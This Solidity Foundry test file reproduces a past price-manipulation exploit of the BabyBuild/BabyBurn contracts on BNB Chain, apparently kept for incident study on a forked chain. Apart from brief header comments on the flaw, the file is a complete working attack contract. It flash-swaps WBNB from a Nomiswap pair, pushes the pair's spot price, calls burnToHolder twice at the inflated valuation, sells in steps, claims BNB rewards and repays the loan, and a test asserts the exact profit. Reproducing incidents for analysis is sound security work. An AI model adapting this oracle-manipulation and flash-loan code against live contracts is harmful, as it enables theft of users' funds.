// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~19.78 BNB left the BabyBurn token (20.20 -> 0.42 BNB); the attacker kept 3.0927 WBNB
// Attacker : https://bscscan.com/address/0x247eba2b3fb5b1fe8880098c1c66b8d69c405600
// Attack Contract : https://bscscan.com/address/0xcc475865273211d3e4a82bf7b2d04adf8b8fb93f
// Vulnerable Contract : https://bscscan.com/address/0x1604d38971d367c901cd5f4e73a3574e2df46aca
// Attack Tx : https://bscscan.com/tx/0xe197cebfd32418c823d6d5a315f70a43fa6b8f6c9be6e4f5409c0232982f532d

// @Info
// Vulnerable Contract Code (BabyBuild) : https://bscscan.com/address/0x1604d38971d367c901cd5f4e73a3574e2df46aca#code
// BabyBurn token (pays the BNB) : https://bscscan.com/address/0x40af77a567340108c62d45b15eaf176f4498a666#code

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133838239534584113
//
// The same contract pair as MOON (src/test/2024-03/MOON_exp.sol), deployed earlier for BabyBurn.
// BabyBuild.burnToHolder(amount, inviter) burns the caller's BabyBurn and values it with the PancakeSwap router's quote
// getAmountsOut(amount, [BabyBurn, WBNB]), which is the pair's spot price, then makes the BabyBurn token send that much
// BNB to BabyBuild. The caller is credited deserved / 1e9 BabyBuild tokens, whose reflections receiveRewards pays out in
// BNB. The spot price can be moved inside one transaction.
//
// The attacker flash-swaps 57.47 WBNB from a Nomiswap pair, buys 525,300 BabyBurn, calls burnToHolder with an amount
// quoted at that pushed price, sells the BabyBurn back to the pair in steps of 10,500 (the BabyBurn token's own fee
// sales refill its BNB), burns a second time, sells the rest, claims the reflection with receiveRewards, wraps it and
// repays the flash swap. The amounts (loan, buy, the two burns, the 10,500 step) are the attack's own. The attack
// contract held 0.01 WBNB of the attacker's own before the transaction; the attack contract here is given the same
// 0.01 WBNB at deployment. The profit equals the attack contract's WBNB change in the attack transaction
// (0.01 -> 3.102742112580475245) to the wei.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IWBNB is IERC20 {
    function deposit() external payable;
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
    function sync() external;
}

interface IBabyBuild {
    function setInvitation(address inviter) external;
    function burnToHolder(uint256 amount, address inviter) external;
    function receiveRewards(address to) external;
}

IWBNB constant WBNB = IWBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant BABY = IERC20(0x40AF77a567340108C62D45b15EAf176f4498A666);
IPair constant NOMI_PAIR = IPair(0xe2Bbf54Dc0ccDD0Cf6270f2aF2f62FF79903Bb27); // USDT/WBNB on Nomiswap, token1 = WBNB
IPair constant BABY_PAIR = IPair(0x8d44E635C66d5364b53b69644167CA2FCCEAA3b1); // token0 = BabyBurn, token1 = WBNB
IBabyBuild constant BUILD = IBabyBuild(0x1604d38971d367C901Cd5F4e73a3574E2df46aCa);

contract BabyBurn_exp is BaseTestWithBalanceLog {
    BabyBurnAttacker attackContract;

    function setUp() public {
        // The state just before the attack transaction (the 52nd of block 36_462_548).
        vm.createSelectFork("bsc", bytes32(0xe197cebfd32418c823d6d5a315f70a43fa6b8f6c9be6e4f5409c0232982f532d));
        attackContract = new BabyBurnAttacker{value: 0.01 ether}();
        attacker = address(attackContract);
        fundingToken = address(WBNB);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(BABY), "BabyBurn");
        vm.label(address(NOMI_PAIR), "Nomiswap USDT/WBNB pair");
        vm.label(address(BABY_PAIR), "BabyBurn/WBNB pair");
        vm.label(address(BUILD), "BabyBuild");
    }

    function testExploit() public balanceLog {
        uint256 tokenBnb = address(BABY).balance;
        uint256 before = WBNB.balanceOf(address(attackContract));

        attackContract.attack();

        uint256 profit = WBNB.balanceOf(address(attackContract)) - before;
        emit log_named_decimal_uint("BabyBurn token BNB before", tokenBnb, 18);
        emit log_named_decimal_uint("BabyBurn token BNB after", address(BABY).balance, 18);
        emit log_named_decimal_uint("Attacker WBNB profit", profit, 18);
        assertEq(profit, 3_092_742_112_580_475_245);
    }
}

contract BabyBurnAttacker {
    address constant ATTACKER_EOA = 0x247eBA2B3FB5B1fE8880098c1C66B8d69C405600; // the inviter the attack set
    uint256 constant FLASH = 57_470_000_000_000_000_000;
    uint256 constant BUY_IN = 57_471_296_819_545_284_514; // the loan plus 0.0013 WBNB of its own
    uint256 constant BABY_BOUGHT = 525_300 ether;
    uint256 constant FIRST_BURN = 87_574_273_305_196_279_847_455;
    uint256 constant SECOND_BURN = 3_762_123_723_624_516_072_756;
    uint256 constant STEP = 10_500 ether;
    uint256 constant REPAY = 57_527_980_000_000_000_000;

    constructor() payable {
        WBNB.deposit{value: msg.value}(); // the 0.01 WBNB the attack contract already held
    }

    function attack() external {
        NOMI_PAIR.sync();
        BABY_PAIR.sync();
        NOMI_PAIR.swap(0, FLASH, address(this), "0x0");
    }

    function nomiswapCall(address, uint256, uint256, bytes calldata) external {
        require(msg.sender == address(NOMI_PAIR), "not pair");
        BUILD.setInvitation(ATTACKER_EOA);
        WBNB.transfer(address(BABY_PAIR), BUY_IN);
        BABY_PAIR.swap(BABY_BOUGHT, 0, address(this), "");
        BABY.transfer(address(BABY_PAIR), 1); // makes the token sell its fee BabyBurn at the pushed price
        BUILD.burnToHolder(FIRST_BURN, address(this));
        sell(STEP - 1);
        for (uint256 i = 0; i < 9; i++) sell(STEP);
        BUILD.burnToHolder(SECOND_BURN, address(this));
        while (BABY.balanceOf(address(this)) > STEP) sell(STEP);
        sell(BABY.balanceOf(address(this)));

        uint256 bnb = address(this).balance;
        BUILD.receiveRewards(address(this));
        WBNB.deposit{value: address(this).balance - bnb}();
        WBNB.transfer(address(NOMI_PAIR), REPAY);
    }

    // Transfer BabyBurn into the pair and take WBNB out, priced with the pair's 0.25% fee.
    function sell(uint256 amount) internal {
        uint256 have = BABY.balanceOf(address(this));
        if (amount > have) amount = have;
        if (amount == 0) return;
        BABY.transfer(address(BABY_PAIR), amount);
        (uint256 rBaby, uint256 rWbnb,) = BABY_PAIR.getReserves();
        uint256 amountIn = BABY.balanceOf(address(BABY_PAIR)) - rBaby;
        BABY_PAIR.swap(0, amountIn * 9975 * rWbnb / (rBaby * 10_000 + amountIn * 9975), address(this), "");
    }

    receive() external payable {}
}
